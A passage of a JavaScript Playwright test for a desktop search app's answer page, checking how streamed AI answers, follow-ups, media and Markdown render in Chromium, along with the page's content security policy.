// Streaming answers in the page: template.html in Chromium: a streamed turn renders incrementally (earlier turns' DOM
// untouched), follow-ups wait for their nonce, the plain-browser fallback. The SSE parsers and the pushes they queue
// are tested in Rust over the same tests/fixtures/*.sse: src/core/answers/tests.rs.
// node tests/stream.test.js [out dir]   (panel-to-end*.png)
const fs = require("fs"), path = require("path");
let n = 0;
const ok = (c, m) => { if (!c) { console.error("FAIL: " + m); process.exit(1); } n++; };
const ROOT = path.join(__dirname, "..");

// --- The page in Chromium: pushes, incremental rendering, nonces, fallbacks ---
const { chromium } = require(process.env.PLAYWRIGHT || "playwright");
const { until, settled, poll } = require("./lib/wait");
const { freeze, thaw } = require("./lib/animation");
const out = process.argv[2];
const LIBDIR = path.join(ROOT, "QuickSearch", "lib");
const template = fs.readFileSync(path.join(ROOT, "QuickSearch", "template.html"), "utf8");
const pageHtml = (d, look = {}) => template.replace("__QS_DATA__", JSON.stringify(d).replace(/</g, "\\u003c"))
  .replace("__QS_VIEW__", look.view || "advanced").replace("__QS_THEME__", look.theme || "dark").replace("__QS_SIZE__", look.size || "m")
  .replace("__QS_CALM__", look.calm ? "calm" : "");

// Template: a CSP, nothing from the web, no inline scripts or handlers
ok(/http-equiv="Content-Security-Policy" content="default-src 'self'; script-src 'self';/.test(template), "CSP meta in the template");
const pageJs = fs.readFileSync(path.join(LIBDIR, "qs-page.js"), "utf8");
ok(!/(src|href)=["']https?:|url\(["']?https?:|\/\/(cdnjs|cdn\.jsdelivr|fonts\.g|icons\.duckduckgo)/i.test(template + pageJs), "no external URLs in the template or page script");
ok((pageJs.match(/https:\/\/[\w.-]+/g) || []).every((u) => ["https://www.google.com", "https://www.youtube-nocookie.com", "https://player.vimeo.com"].includes(u)),
  "the page's only outside addresses: Google's favicon service and the two players (loaded after a click)");
ok(!/<script>(?!<)/.test(template) && !/\son[a-z]+=/i.test(template), "no inline scripts or event handlers");

const BASE = {
  kind: "answer", provider: "Gemini", question: "How do I debounce a search box?", context: "", files: [], label: "Quick Search · Flash",
  created: "2026-10-12T09:41:00", requestedModel: "claude-sonnet-5-5", effort: "medium", followup: true, nonce: "n0",
  elapsedMs: 4200, error: "", model: "claude-sonnet-5-5", stop: "end_turn",
  queries: [{ query: "debounce input", results: [0, 1], error: "" }],
  sources: [{ url: "https://developer.mozilla.org/x", title: "setTimeout()", host: "developer.mozilla.org" },
    { url: "https://lodash.com/docs/#debounce", title: "Lodash", host: "lodash.com" }],
  parts: [{ t: "Wrap the handler so it runs once typing pauses.", c: [0] }, { t: "\n\nKeep it **short**.", c: [] }],
  usage: { input: 5400, cached: 0, output: 380, searches: 1, usd: 0.002 },
  followups: [],
};
const STREAMED = [
  "Use a **ref** to keep the timer between renders.\n\n",
  "```js\nconst t = useRef();\nuseEffect(() => () => clearTimeout(t.current), []);\n```\n\n",
  "- Cancel in the cleanup\n- [x] Works with `useCallback`\n- [ ] Needs a test\n\n> [!TIP]\n> Prefer a custom hook.",
];

// Stand-in favicons (no network here); react.dev has none, so its letter shows
const FAVICONS = { "developer.mozilla.org": ["#000", "M"], "lodash.com": ["#3492ff", "_"] };
const favicon = (route, u) => {
  const f = FAVICONS[u.searchParams.get("domain")];
  if (!f) return route.abort();
  return route.fulfill({ contentType: "image/svg+xml", body: `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64"><rect width="64" height="64" fill="${f[0]}"/>` +
    `<text x="32" y="46" font-family="Arial" font-weight="700" font-size="40" fill="#fff" text-anchor="middle">${f[1]}</text></svg>` });
};

(async () => {
  const browser = await chromium.launch(process.env.CHROMIUM ? { executablePath: process.env.CHROMIUM } : {});
  const ctx = await browser.newContext({ viewport: { width: 640, height: 900 } });
  let served = {};
  const external = [], errors = [];
  const handle = (route) => {
    const u = new URL(route.request().url());
    if (u.hostname === "www.google.com" && u.pathname === "/s2/favicons") return favicon(route, u);
    if (u.hostname !== "qs.localhost") { external.push(u.href); return route.abort(); }
    const rel = decodeURIComponent(u.pathname.slice(1));
    if (rel === "lib/menu.js" || rel === "lib/menu.css") return route.fulfill({ path: path.join(ROOT, "settings", rel.slice(4)), contentType: rel.endsWith(".js") ? "text/javascript" : "text/css" });   // (qsguard Served::Shared)
    if (rel.startsWith("lib/")) return route.fulfill({ path: path.join(LIBDIR, rel.slice(4)), contentType: rel.endsWith(".js") ? "text/javascript" : "font/woff2" });
    return served[rel] ? route.fulfill({ contentType: "text/html", body: served[rel] }) : route.fulfill({ status: 404, body: "" });
  };
  await ctx.route("**/*", handle);
  // The page clock belongs to its context: the pages that need it (the replay's 100 ms, the browser's 2 s poll) get a context of
  // their own, so no other page of this test runs on a fake clock
  const clockCtx = await browser.newContext({ viewport: { width: 640, height: 900 } });
  await clockCtx.route("**/*", handle);
  const open = async (d, { ipc = true, file = "a.html", look = {}, clock = false } = {}) => {
    served[file] = pageHtml(d, look);
    const p = await (clock ? clockCtx : ctx).newPage();
    p.on("pageerror", (e) => errors.push(e.message));
    if (clock) await p.clock.install();
    if (ipc) await p.addInitScript(() => { window.__msgs = []; window.ipc = { postMessage: (m) => window.__msgs.push(m) }; });
    await p.goto("http://qs.localhost/" + encodeURIComponent(file) + "?panel&shown");
    await p.waitForSelector("main > *", { state: "attached" });
    return p;
  };
  const msgs = (p) => p.evaluate(() => window.__msgs);
  const push = (p, m) => p.evaluate((m) => window.qsStream(m), m);
  const op = (o) => Object.assign({ cmd: "qs-stream", file: "a.html" }, o);

  // A follow-up streaming in: only its turn changes
  const d1 = JSON.parse(JSON.stringify(BASE));
  d1.followups = [
    { nonce: "f1", question: "And with React?", created: "2026-10-12T09:42:10", elapsedMs: 2100, error: "", model: "claude-sonnet-5-5", stop: "end_turn",
      queries: [], sources: [], parts: [{ t: "Keep the function stable with `useMemo`.", c: [] }], usage: { input: 6100, cached: 5300, output: 120, usd: 0.0004 } },
    { nonce: "f2", question: "Show me the hook?", created: new Date().toISOString(), pending: true, deadline: Date.now() + 600000 },
  ];
  let p = await open(d1);
  let sent = await msgs(p);
  ok(sent.includes("stream-ready:a.html"), "a page with a running turn asks for what streamed so far");
  ok(!sent.some((m) => m.startsWith("busy:")), "the page posts no busy: (Rondell doesn't read it)");
  ok(sent.indexOf("title:How do I debounce a search box?") >= 0 && sent.indexOf("title:How do I debounce a search box?") < sent.indexOf("stream-ready:a.html"),
    "the header's title is the first question, posted before stream-ready: " + sent.join(" | "));
  ok(await p.$eval(".composer textarea", (e) => e.disabled) && (await p.getAttribute(".composer .send", "aria-label")) === "Stop", "composer disabled, its button stops");
  // Mark the earlier turns' nodes, open the first answer's sources and select some of its text
  await p.evaluate(() => {
    document.querySelectorAll(".first .answer, [data-nonce=f1] .answer, .first .actions, .first .model-row").forEach((e) => { e.__mark = 1; });
    document.querySelector(".first .sources-btn").click();
    const r = document.createRange();
    r.selectNodeContents(document.querySelector(".first .answer p"));
    getSelection().addRange(r);
  });
  await push(p, op({ op: "status", nonce: "f2", turn: 2, phase: "searching", query: "react debounce hook", deadline: Date.now() + 600000 }));
  ok((await p.textContent("[data-nonce=f2] .phase")) === "Searching “react debounce hook”…", "status: searching with the query");
  await push(p, op({ op: "sources", nonce: "f2", sources: [{ url: "https://react.dev/reference/react/useRef", title: "useRef", host: "react.dev" }], queries: [{ query: "react debounce hook", results: [0] }] }));
  ok((await p.textContent("[data-nonce=f2] .phase")) === "Reading 1 source…", "the search's results came: reading them");
  ok((await p.textContent("[data-nonce=f2] .pending .sources-btn")).trim().endsWith("1 source"), "sources arrive before the text, in the status line");
  ok(await p.$eval("[data-nonce=f2] .pending", (e) => e.nextElementSibling.matches(".sources-panel[hidden]")), "their list (closed) under the status line");
  ok((await p.textContent("[data-nonce=f2] .model-row .nm")) === "Flash" && await p.$("[data-nonce=f2] .model-row .logo"), "a running turn has its model row at once");
  await push(p, op({ op: "delta", nonce: "zzz", t: "WRONG" }));
  await push(p, op({ op: "delta", nonce: "f2", t: STREAMED[0] }));
  await push(p, op({ op: "delta", nonce: "f2", c: [0] }));
  await push(p, op({ op: "delta", nonce: "f2", t: STREAMED[1] }));
  // A burst comes out at a steady pace over a few tenths of a second
  const shows = (text) => p.waitForFunction((t) => (document.querySelector("[data-nonce=f2] .answer")?.textContent || "").includes(t), text);
  await shows("clearTimeout");
  ok(!(await p.textContent("body")).includes("WRONG"), "a push for another nonce is ignored");
  ok(await p.$eval("[data-nonce=f2] .answer.streaming", (e) => e.textContent.startsWith("Use a ref")), "text renders as it streams");
  ok(await p.$eval("[data-nonce=f2] .answer a.cite", (e) => e.textContent === "react"), "a cited part gets its chip while streaming");
  ok(!(await p.$("[data-nonce=f2] .answer .hljs-keyword")) && !(await p.$("[data-nonce=f2] .code")), "code isn't highlighted until the turn completes");
  await push(p, op({ op: "delta", nonce: "f2", t: STREAMED[2] }));
  await shows("Prefer a custom hook.");
  if (out) {
    fs.mkdirSync(out, { recursive: true });
    await p.evaluate(() => getSelection().removeAllRanges());
    // The native header (PanelHeader): the conversation's title, History and close; the status text held mid-shimmer
    const icons = `<svg xmlns="http://www.w3.org/2000/svg" width="80" height="30" fill="none" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">` +
      `<g transform="translate(8 8) scale(.583)" stroke="#87867f"><path d="M12 4a8 8 0 100 16 8 8 0 000-16zM12 8v4.5l3 1.5"/></g>` +
      `<g transform="translate(48 8) scale(.583)" stroke="#c2c0b6"><path d="M6 6l12 12M18 6L6 18"/></g></svg>`;
    await p.addStyleTag({ content: `html.panel body { background: #1c1b1a; } html.panel main { padding-top: 66px !important; }
      html.panel body::before { content: "How do I debounce a search box?"; position: absolute; z-index: 4; inset: 0 0 auto 0; height: 56px; display: flex; align-items: center;
        padding: 0 22px; font: 600 13.5px "Segoe UI", system-ui, sans-serif; color: #faf9f5; background: inherit; }
      .pending .phase { animation-play-state: paused; animation-delay: -0.75s; }
      html.panel body::after { content: ""; position: absolute; z-index: 4; top: 13px; right: 10px; width: 80px; height: 30px;
        background: url('data:image/svg+xml,${encodeURIComponent(icons)}'); }` });
    await p.evaluate(() => document.querySelector(".first .sources-btn").click());
    await p.setViewportSize({ width: 640, height: Math.max(600, await p.evaluate(() => document.documentElement.scrollHeight)) });
    await settled(p);
    await p.screenshot({ path: path.join(out, "panel-streaming.png") });
    await p.setViewportSize({ width: 640, height: 900 });
    await p.evaluate(() => {
      document.querySelector(".first .sources-btn").click();
      const r = document.createRange();
      r.selectNodeContents(document.querySelector(".first .answer p"));
      getSelection().addRange(r);
    });
  }
  ok(await p.$eval("[data-nonce=f2] .answer .task.done", (e) => !!e) && await p.$eval("[data-nonce=f2] blockquote.callout[data-kind=tip] .callout-label", (e) => e.textContent === "Tip"), "task lists and callouts");
  const kept = await p.evaluate(() => ({
    nodes: [...document.querySelectorAll(".first .answer, [data-nonce=f1] .answer, .first .actions, .first .model-row")].every((e) => e.__mark === 1),
    open: !document.querySelector(".first .sources-panel").hidden,
    sel: getSelection().toString().startsWith("Wrap the handler"),
  }));
  ok(kept.nodes && kept.open && kept.sel, "earlier turns keep their DOM, open sources and selection while a turn streams");
  // Done: the turn renders from the final data, with highlighted code; the composer comes back
  const final = JSON.parse(JSON.stringify(d1));
  final.followups[1] = { nonce: "f2", question: "Show me the hook?", created: d1.followups[1].created, elapsedMs: 3000, error: "", model: "claude-sonnet-5-5", stop: "end_turn",
    queries: [{ query: "react debounce hook", results: [0] }], sources: [{ url: "https://react.dev/reference/react/useRef", title: "useRef", host: "react.dev" }],
    parts: [{ t: STREAMED[0], c: [0] }, { t: STREAMED[1] + STREAMED[2], c: [] }], usage: { input: 7000, cached: 6000, output: 300, usd: 0.001 } };
  await push(p, op({ op: "done", nonce: "f2", turn: 2, data: final }));
  ok(await p.$eval("[data-nonce=f2] .answer .hljs-keyword", (e) => !!e) && !(await p.$("[data-nonce=f2] .pending")), "done: final render, code highlighted");
  ok((await p.textContent("[data-nonce=f2] .actions .sources-btn")).trim() === "r1 source" && await p.$eval("[data-nonce=f2] .sources-btn .stack i", (i) => !i.querySelector("img")), "done: sources move to the row under the answer; no favicon, the letter");
  ok(!(await p.$eval(".composer textarea", (e) => e.disabled)) && (await p.getAttribute(".composer .send", "aria-label")) === "Send", "done: composer back");
  ok(!(await msgs(p)).some((m) => m.startsWith("busy:")), "done: still no busy: post");
  ok(await p.evaluate(() => [...document.querySelectorAll(".first .answer, [data-nonce=f1] .answer")].every((e) => e.__mark === 1)), "done: earlier turns untouched");

  // Asking a follow-up: it carries a nonce; only a push with that nonce answers it; Stop
  await p.fill(".composer textarea", "Any pitfalls?");
  await p.press(".composer textarea", "Enter");
  sent = await msgs(p);
  const ask = JSON.parse(sent.filter((m) => m.startsWith("followup:")).pop().slice(9));
  ok(ask.file === "a.html" && ask.text === "Any pitfalls?" && /^[0-9a-f]{16}$/.test(ask.nonce) && ask.retry === "", "followup carries a nonce");
  await push(p, op({ op: "done", nonce: "f2", data: final }));
  ok(await p.$(`[data-nonce="${ask.nonce}"] .pending`), "a done push for another turn doesn't end the wait");
  await p.click(`[data-nonce="${ask.nonce}"] .stop`);
  ok((await msgs(p)).includes("stop:" + JSON.stringify({ file: "a.html", nonce: ask.nonce })), "Stop sends the turn's nonce");
  await push(p, op({ op: "error", nonce: ask.nonce, error: "HTTP 529 Overloaded", retry: true }));
  ok((await p.textContent(`[data-nonce="${ask.nonce}"] .note`)).includes("Gemini: HTTP 529"), "error note names the provider");
  await p.click(`[data-nonce="${ask.nonce}"] .retry`);
  const again = JSON.parse((await msgs(p)).filter((m) => m.startsWith("followup:")).pop().slice(9));
  ok(again.retry === ask.nonce && again.text === "Any pitfalls?" && again.nonce !== ask.nonce, "Retry asks again, replacing the failed turn");
  ok(!(await p.$(`[data-nonce="${ask.nonce}"]`)) && await p.$(`[data-nonce="${again.nonce}"] .pending`), "the failed turn is replaced");
  await p.evaluate(() => window.qsFollowFailed());
  ok((await p.textContent(`[data-nonce="${again.nonce}"] .note`)).includes("couldn't be sent") && !(await p.$eval(".composer textarea", (e) => e.disabled)), "qsFollowFailed ends the wait");
  // A second follow-up refused by the worker (one at a time per page): the question goes back into the composer
  await p.fill(".composer textarea", "Second?");
  await p.press(".composer textarea", "Enter");
  const second = JSON.parse((await msgs(p)).filter((m) => m.startsWith("followup:")).pop().slice(9));
  await push(p, op({ op: "error", nonce: second.nonce, busy: true, error: "A follow-up is still running on this answer." }));
  ok((await p.inputValue(".composer textarea")) === "Second?", "refused follow-up: the question is back in the composer");
  ok(!errors.length, "no page errors: " + errors.join("; "));
  await p.close();

  // A first answer that's still pending when the panel opens it: replayed pushes, then done
  const pend = { kind: "pending", question: "Q?", context: "", files: [], label: "Quick Search · Haiku", created: new Date().toISOString(), nonce: "n9", deadline: Date.now() + 600000, provider: "Claude" };
  p = await open(pend, { clock: true });
  ok(await p.$(".first .pending") && !(await p.$(".composer")), "pending first answer: a status line, no composer yet");
  ok((await p.textContent(".first .pending .phase")) === "Waiting for the model…", "nothing heard yet: waiting for the model");
  ok(!(await p.$(".spinner")) && !(await p.$(".elapsed")) && !/\d+ s\b/.test(await p.textContent(".first .pending")), "no spinner and no seconds");
  ok((await msgs(p)).includes("title:Q?"), "a pending first answer's title is its question");
  // Status text per phase
  const phaseOf = () => p.textContent(".first .pending .phase");
  for (const [o, want] of [[{ phase: "thinking" }, "Thinking…"], [{ phase: "searching" }, "Searching the web…"], [{ phase: "searching", query: "node 24" }, "Searching “node 24”…"],
    [{ phase: "writing" }, "Writing…"], [{ phase: "retrying", note: "Overloaded, trying again in 8 s…" }, "Overloaded, trying again in 8 s…"]]) {
    await push(p, op(Object.assign({ op: "status", nonce: "n9" }, o)));
    ok((await phaseOf()) === want, `status ${JSON.stringify(o)}: ${await phaseOf()}`);
  }
  // A replay (T28) brings the kept sources op first: the search after it still reads its results
  await push(p, [op({ op: "sources", nonce: "n9", sources: BASE.sources, queries: [{ query: "node 24", results: [0, 1], error: "" }] }),
    op({ op: "status", nonce: "n9", phase: "searching", query: "node 24" })]);
  ok((await phaseOf()) === "Reading 2 sources…", "a replayed op array, sources first: " + await phaseOf());
  await push(p, [op({ op: "status", nonce: "n9", phase: "thinking" }), op({ op: "delta", nonce: "n9", t: "Hello " }), op({ op: "delta", nonce: "n9", t: "world" })]);
  await p.clock.runFor(100);   // a replay is shown at once, in the page's next frame: 100 ms of the page's clock, whatever the PC is doing
  ok((await p.textContent(".first .answer")).startsWith("Hello world"), "a replay (array) renders what streamed so far");
  const fin = Object.assign({}, BASE, { question: "Q?", nonce: "n9", parts: [{ t: "Hello world.", c: [] }], provider: "Claude", followups: undefined });
  await push(p, op({ op: "done", nonce: "n9", turn: 0, data: fin }));
  ok((await p.textContent(".first .answer")).trim() === "Hello world." && await p.$(".composer"), "done: the answer, and the composer");
  await p.close();

  // A generating turn: its one wait counts up; its picture comes as a media op, here replayed mid-stream (T28), and stays
  const PNG = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==";
  const made = { mime: "image/png", name: "Generated.png", size: 70, data: PNG };
  p = await open(pend);
  await push(p, op({ op: "status", nonce: "n9", phase: "waiting", note: "Making a picture… 1:20", deadline: Date.now() + 900000 }));
  ok((await p.textContent(".first .pending .phase")) === "Making a picture… 1:20", "the wait says how long it's been");
  await push(p, [op({ op: "status", nonce: "n9", phase: "writing" }), op({ op: "media", nonce: "n9", m: made })]);
  await p.waitForSelector(".first .answer .media-pic img.data-img");
  ok(await p.$(".first .pending") && !(await p.$(".composer")), "the turn still runs under its picture");
  await p.click(".first .pic-copy");
  ok((await msgs(p)).includes("copypic:" + JSON.stringify({ data: PNG })), "Copy works while the turn runs");
  const finMade = Object.assign({}, BASE, { question: "Q?", nonce: "n9", provider: "OpenAI", parts: [{ t: "", c: [], m: made }], sources: [], queries: [], usage: { input: 0, cached: 0, output: 0, searches: 0, usd: null }, followups: undefined });
  await push(p, op({ op: "done", nonce: "n9", turn: 0, data: finMade }));
  ok(await p.$(".first .answer .media-pic .pic-save") && !(await p.$(".first .pending")) && await p.$(".composer"), "done: the picture and its buttons, and the composer");
  await p.close();

  // A sound the same way: a player that done doesn't reload (one blob: URL per file), its buttons while the turn runs
  const sound = { mime: "audio/mpeg", name: "Generated.mp3", size: 3, made: "made 1.mp3", data: "SUQz" };
  p = await open(pend);
  await push(p, [op({ op: "status", nonce: "n9", phase: "writing" }), op({ op: "media", nonce: "n9", m: sound })]);
  await p.waitForSelector(".first .answer .media-made audio");
  const blob = await p.$eval(".first .media-made audio", (a) => a.src);
  ok(blob.startsWith("blob:") && (await p.$$(".first .made-act")).length === 3 && await p.$(".first .pending"), "the sound and its buttons under a running turn");
  await push(p, op({ op: "done", nonce: "n9", turn: 0, data: Object.assign({}, finMade, { parts: [{ t: "", c: [], m: sound }] }) }));
  ok((await p.$eval(".first .media-made audio", (a) => a.src)) === blob && !(await p.$(".first .pending")), "done keeps its blob: URL");
  // The worker's ticker has no gate: a tick in flight can come after done, which a turn that's over ignores
  await push(p, op({ op: "status", nonce: "n9", phase: "waiting", note: "Making a sound… 0:15", deadline: Date.now() + 900000 }));
  ok(!(await p.$(".first .pending")) && await p.$(".composer"), "a late tick doesn't make it wait again");
  await p.close();

  // Every sound type the worker names a file for plays
  for (const mime of ["audio/mp3", "audio/x-wav", "audio/wave", "audio/m4a"]) {
    p = await open(pend);
    await push(p, [op({ op: "status", nonce: "n9", phase: "writing" }), op({ op: "media", nonce: "n9", m: Object.assign({}, sound, { mime }) })]);
    await p.waitForSelector(".first .answer .media-made audio");
    ok(await p.$(".first .answer .media-made audio"), mime + " plays");
    await p.close();
  }

  // Pacing: a push is drawn in the next frame (requestAnimationFrame, no timer), and a steady stream shows as it arrives
  const n9 = (o) => op(Object.assign({ nonce: "n9" }, o));
  const answerText = () => p.evaluate(() => (document.querySelector(".first .answer") || {}).textContent || "");
  p = await open(pend);
  const next = await p.evaluate((m) => new Promise((res) => {
    const delays = [], st = window.setTimeout;
    window.setTimeout = (f, d, ...a) => { delays.push(d); return st(f, d, ...a); };
    window.qsStream(m);
    requestAnimationFrame(() => { window.setTimeout = st; res({ text: (document.querySelector(".first .answer") || {}).textContent || "", delays }); });
  }), n9({ op: "delta", t: "Drawn in the next frame. " }));
  ok(next.text.trim() === "Drawn in the next frame." && !next.delays.includes(40), "a push is drawn in the next frame, by requestAnimationFrame, not a 40 ms timer: " + JSON.stringify(next));
  // 22 characters every 40 ms (the worker's push rate); each frame's text is read once the frame is drawn
  const lags = await p.evaluate(async (base) => {
    const el = document.querySelector(".first .answer"), seen = [], pushes = [];
    let on = true, len = "Drawn in the next frame. ".length;
    const frame = (ts) => {
      const ch = new MessageChannel();
      ch.port1.onmessage = () => seen.push([ts, el.textContent.length]);
      ch.port2.postMessage(0);
      if (on) requestAnimationFrame(frame);
    };
    requestAnimationFrame(frame);
    for (let i = 0; i < 40; i++) {
      await new Promise((r) => setTimeout(r, 40));
      const t = "quick brown fox jumps ";
      window.qsStream(Object.assign({}, base, { op: "delta", t }));
      len += t.length;
      pushes.push([performance.now(), len - 1]);   // (what's drawn ends without the trailing space)
    }
    await new Promise((r) => setTimeout(r, 300));
    on = false;
    return pushes.map(([at, want]) => { const s = seen.find(([ts, n]) => ts >= at && n >= want); return s ? Math.round(s[0] - at) : 1e9; }).sort((a, b) => a - b);
  }, n9({}));
  ok(lags[Math.floor(lags.length * 0.9)] <= 34 && lags[lags.length - 1] < 100, "a steady stream shows each push within a frame or two of its arrival (ms, sorted): " + lags.join(","));
  await p.close();

  // The end of the turn: a burst still coming out shows at once; when the final text is what streamed, the streamed blocks
  // stay (the same nodes; code gets highlighted on them)
  p = await open(pend);
  const TAIL = "```js\nconst x = 1;\n```\n\n" + "More words to come out. ".repeat(120) + "The very end.";
  const end = await p.evaluate(({ base, text, data }) => new Promise((res) => {
    window.qsStream(Object.assign({}, base, { op: "delta", t: "Intro paragraph.\n\n" }));
    requestAnimationFrame(() => {
      const a = document.querySelector(".first .answer");
      a.firstElementChild.__mark = 1;
      window.qsStream(Object.assign({}, base, { op: "delta", t: text }));
      requestAnimationFrame(() => requestAnimationFrame(() => {
        const before = a.textContent.includes("The very end.");
        window.qsStream(Object.assign({}, base, { op: "done", data }));
        const b = document.querySelector(".first .answer");
        res({ before, after: b.textContent.trim().endsWith("The very end."), same: a === b, mark: b.firstElementChild.__mark === 1,
          code: !!b.querySelector(".code .hljs-keyword"), busy: b.classList.contains("streaming") || b.hasAttribute("aria-busy"),
          pending: !!document.querySelector(".first .pending"), actions: !!document.querySelector(".first .actions .copy-answer") });
      }));
    });
  }), { base: n9({}), text: TAIL, data: Object.assign({}, BASE, { question: "Q?", nonce: "n9", provider: "Claude", followups: undefined, sources: [], queries: [],
    parts: [{ t: "Intro paragraph.\n\n" + TAIL, c: [] }] }) });
  ok(!end.before && end.after, "a 3,000-character burst comes out over a few frames, and what's left of it shows at once when the turn ends: " + JSON.stringify(end));
  ok(end.same && end.mark && end.code && !end.busy && !end.pending && end.actions, "done with the text that streamed: the streamed nodes stay, code is highlighted, the turn's row comes: " + JSON.stringify(end));
  await p.close();
  // A growing code fence gets its new lines in the same <pre> (no re-render per push); closed, it renders as usual
  p = await open(pend);
  const preText = (want) => until(p, (w) => { const c = document.querySelector(".first .answer pre code"); return !!c && c.textContent === w; }, want, { what: "the code " + JSON.stringify(want) }).catch(() => {});
  await push(p, n9({ op: "delta", t: "Code:\n\n```js\nconst a = 1;\n" }));
  await preText("const a = 1;\n");
  await p.evaluate(() => { document.querySelector(".first .answer pre").__mark = 1; });
  await push(p, n9({ op: "delta", t: "let b = 2;\n\n  if (a) {" }));
  await preText("const a = 1;\nlet b = 2;\n\n  if (a) {\n");
  const fence = await p.evaluate(() => { const pre = document.querySelector(".first .answer pre"); return { mark: pre.__mark === 1, text: pre.textContent, n: document.querySelectorAll(".first .answer pre").length }; });
  ok(fence.mark && fence.n === 1 && fence.text === "const a = 1;\nlet b = 2;\n\n  if (a) {\n", "a growing code fence keeps its <pre> and gets the new lines: " + JSON.stringify(fence));
  await push(p, n9({ op: "delta", t: " b++; }\n```\n\nAfter." }));
  await until(p, () => ((document.querySelector(".first .answer") || {}).textContent || "").includes("After."), null, { what: "the text after the fence" });
  ok(await p.$eval(".first .answer pre code", (c) => c.textContent === "const a = 1;\nlet b = 2;\n\n  if (a) { b++; }\n"), "the closed fence's code is all there");
  await p.close();

  // A final text other than what streamed renders anew
  p = await open(pend);
  await push(p, n9({ op: "delta", t: "Streamed text." }));
  await until(p, () => ((document.querySelector(".first .answer") || {}).textContent || "").trim() === "Streamed text.", null, { what: "the streamed text" });
  await p.evaluate(() => { document.querySelector(".first .answer > p").__mark = 1; });
  await push(p, n9({ op: "done", turn: 0, data: Object.assign({}, BASE, { question: "Q?", nonce: "n9", provider: "Claude", followups: undefined, sources: [], queries: [], parts: [{ t: "Final text.", c: [] }] }) }));
  ok(await p.$eval(".first .answer", (a) => a.textContent.trim() === "Final text." && !a.querySelector("p").__mark), "done with another text: the turn renders from it");
  await p.close();
  // A link definition arriving after the paragraph that uses it: the done render resolves it
  p = await open(pend);
  const REF = "See [the docs][d] now.\n\nMore text.\n\n[d]: https://example.com/docs\n";
  await push(p, n9({ op: "delta", t: REF }));
  await until(p, () => ((document.querySelector(".first .answer") || {}).textContent || "").includes("More text."), null, { what: "the streamed text" });
  await push(p, n9({ op: "done", turn: 0, data: Object.assign({}, BASE, { question: "Q?", nonce: "n9", provider: "Claude", followups: undefined, sources: [], queries: [], parts: [{ t: REF, c: [] }] }) }));
  ok(await p.$eval(".first .answer", (a) => !!a.querySelector('a[href="https://example.com/docs"]') && a.querySelector("a").textContent === "the docs" && !a.textContent.includes("[d]")),
    "a late link definition: done renders the link it defines: " + await answerText());
  await p.close();

  // The streaming tail's half-written marks are closed for drawing: no raw ** or ` flashes, nothing after them restyles
  p = await open(pend);
  const tail = async (t, sel, want) => {
    await push(p, n9({ op: "delta", t }));
    await until(p, ([sel, want]) => { const a = document.querySelector(".first .answer"), e = a && a.querySelector(sel); return !!e && e.textContent === want; }, [sel, want], { what: `${sel} "${want}"` })
      .catch(() => {});   // (the check says what is drawn)
    return p.evaluate(([sel]) => { const a = document.querySelector(".first .answer"), e = a.querySelector(sel); return { el: e ? e.textContent : null, text: a.textContent }; }, [sel]);
  };
  let tl = await tail("Hello **bold", "strong", "bold");
  ok(tl.el === "bold" && !tl.text.includes("*"), "an unclosed ** draws bold, no raw marks: " + JSON.stringify(tl));
  tl = await tail(" text** and `co", "code", "co");
  ok(tl.el === "co" && !tl.text.includes("`"), "an unclosed backtick draws code: " + JSON.stringify(tl));
  tl = await tail("de` and [site](https://exa", "a", "site");
  ok(tl.el === "site" && !/[[\]()]/.test(tl.text), "a link whose address is still coming draws as its text: " + JSON.stringify(tl));
  tl = await tail("mple.com) then **", "p", "Hello bold text and code and site then");
  ok(tl.text.trim().endsWith("then") && !tl.text.includes("*"), "a mark with nothing after it yet isn't drawn: " + JSON.stringify(tl));
  // Done: drawn from the text as written (a ** left open stays two stars, as a whole render draws it)
  const WRITTEN = "Hello **bold text** and `code` and [site](https://example.com) then **";
  await push(p, n9({ op: "done", turn: 0, data: Object.assign({}, BASE, { question: "Q?", nonce: "n9", provider: "Claude", followups: undefined, sources: [], queries: [], parts: [{ t: WRITTEN, c: [] }] }) }));
  ok((await answerText()).trim() === "Hello bold text and code and site then **", "done: the tail drawn as written: " + await answerText());
  await p.close();

  // A "*" between word characters isn't emphasis while streaming either
  p = await open(pend);
  await push(p, n9({ op: "delta", t: "2*3 is six" }));
  await until(p, () => ((document.querySelector(".first .answer") || {}).textContent || "").includes("six"), null, { what: "the streamed text" });
  ok(await p.$eval(".first .answer", (a) => !a.querySelector("em") && a.textContent.trim() === "2*3 is six"), "a * between digits stays a star, not italics: " + await answerText());
  await p.close();

  // What spans blocks renders whole at done even when the text is what streamed: an HTML block holding Markdown, a link
  // definition inside a quote
  const doneWith = (t) => n9({ op: "done", turn: 0, data: Object.assign({}, BASE, { question: "Q?", nonce: "n9", provider: "Claude", followups: undefined, sources: [], queries: [], parts: [{ t, c: [] }] }) });
  const streamThenDone = async (t, last) => {
    p = await open(pend);
    await push(p, n9({ op: "delta", t }));
    await until(p, (w) => ((document.querySelector(".first .answer") || {}).textContent || "").includes(w), last, { what: "the streamed text" });
    await push(p, doneWith(t));
  };
  await streamThenDone("<details>\n<summary>Hi</summary>\n\nBody **text**\n\n</details>\n\nAfter.", "After.");
  ok(await p.$eval(".first .answer", (a) => !!a.querySelector("details > p > strong")), "done: an HTML block holds the Markdown inside it: " + await p.$eval(".first .answer", (a) => a.innerHTML));
  await p.close();
  await streamThenDone("See [the page][x] now.\n\n> [x]: https://example.com/q\n\nAfter.", "After.");
  ok(await p.$eval(".first .answer", (a) => !!a.querySelector('a[href="https://example.com/q"]') && !a.textContent.includes("[x]")), "done: a link defined inside a quote resolves: " + await answerText());
  await p.close();

  // A fence closed by its backticks plus another mark (as marked reads it) is closed: nothing more goes into its code
  p = await open(pend);
  await push(p, n9({ op: "delta", t: "```js\nfoo\n" }));
  await preText("foo\n");
  await push(p, n9({ op: "delta", t: "```~" }));
  await p.evaluate(() => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r))));
  await push(p, doneWith("```js\nfoo\n```~"));
  ok(await p.$eval(".first .answer pre code", (c) => c.textContent === "foo\n"), "a fence closed by ```~ keeps only its code: " + JSON.stringify(await p.$eval(".first .answer pre code", (c) => c.textContent)));
  await p.close();
  // A file the model made inside an open fence leaves nothing of its token in the code
  p = await open(pend);
  await push(p, n9({ op: "delta", t: "```\nfoo\n" }));
  await preText("foo\n");
